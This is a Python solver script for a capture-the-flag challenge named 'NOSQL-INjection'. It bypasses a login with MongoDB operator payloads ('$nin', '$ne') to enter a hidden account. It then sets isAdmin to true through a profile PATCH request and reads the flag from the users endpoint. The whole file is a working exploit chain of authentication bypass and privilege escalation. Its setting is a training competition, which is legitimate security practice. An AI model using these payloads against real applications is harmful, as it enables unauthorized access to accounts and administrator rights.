#!/usr/bin/env python3
import argparse
import os
import re
import sys

import requests


DEFAULT_GATEWAY = "https://challenges.cncc-2026.xyz/26"
USER_AGENT = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
)
FLAG_RE = re.compile(r"MPTC\{[^}]+\}")
KNOWN_USERS = ["janedoe", "notadmin", "dennieisdaneth"]
VISIBLE_USERNAME = "visiblehuh"


def resolve_target(session, target, authorization):
    if not authorization:
        return target.rstrip("/")

    response = session.get(target, headers={"Authorization": authorization}, timeout=10)
    response.raise_for_status()
    match = re.search(r"https?://[^\s]+", response.text)
    if not match:
        raise RuntimeError(f"could not find challenge URL in gateway response: {response.text!r}")
    return match.group(0).rstrip("/")


def login(session, base_url, username, password_filter):
    response = session.post(
        f"{base_url}/api/login",
        json={"username": username, "password": password_filter},
        timeout=10,
    )
    return response.status_code == 200


def login_hidden_user(session, base_url):
    payloads = [
        {"$nin": KNOWN_USERS},
        VISIBLE_USERNAME,
        "systemhuh",
    ]
    for username in payloads:
        if login(session, base_url, username, {"$ne": None}):
            return True
    return False


def promote_and_rename(session, base_url):
    response = session.patch(
        f"{base_url}/api/profile",
        json={
            "username": VISIBLE_USERNAME,
            "name": "System Account",
            "email": "system@indigonotes.io",
            "isAdmin": True,
            "status": "active",
        },
        timeout=10,
    )
    response.raise_for_status()


def extract_flag(session, base_url):
    response = session.get(f"{base_url}/api/users", timeout=10)
    response.raise_for_status()
    text = response.text
    match = FLAG_RE.search(text)
    if not match:
        raise RuntimeError(f"flag not found in /api/users response: {text}")
    return match.group(0)


def main():
    parser = argparse.ArgumentParser(description="Solve the NOSQL-INjection challenge.")
    parser.add_argument(
        "--target",
        default=DEFAULT_GATEWAY,
        help="Gateway URL or direct challenge base URL.",
    )
    parser.add_argument(
        "--authorization",
        default=os.environ.get("CTFD_AUTHORIZATION", ""),
        help="CTFd Authorization header value. Prefer CTFD_AUTHORIZATION.",
    )
    args = parser.parse_args()

    session = requests.Session()
    session.headers.update({"User-Agent": USER_AGENT, "Content-Type": "application/json"})

    base_url = resolve_target(session, args.target, args.authorization)
    print(f"[*] Target: {base_url}")

    if not login_hidden_user(session, base_url):
        raise RuntimeError("could not log in as the hidden account")

    promote_and_rename(session, base_url)

    session.cookies.clear()
    if not login(session, base_url, VISIBLE_USERNAME, {"$ne": None}):
        raise RuntimeError("could not mint admin token for renamed hidden account")

    flag = extract_flag(session, base_url)
    print(f"[+] FLAG: {flag}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
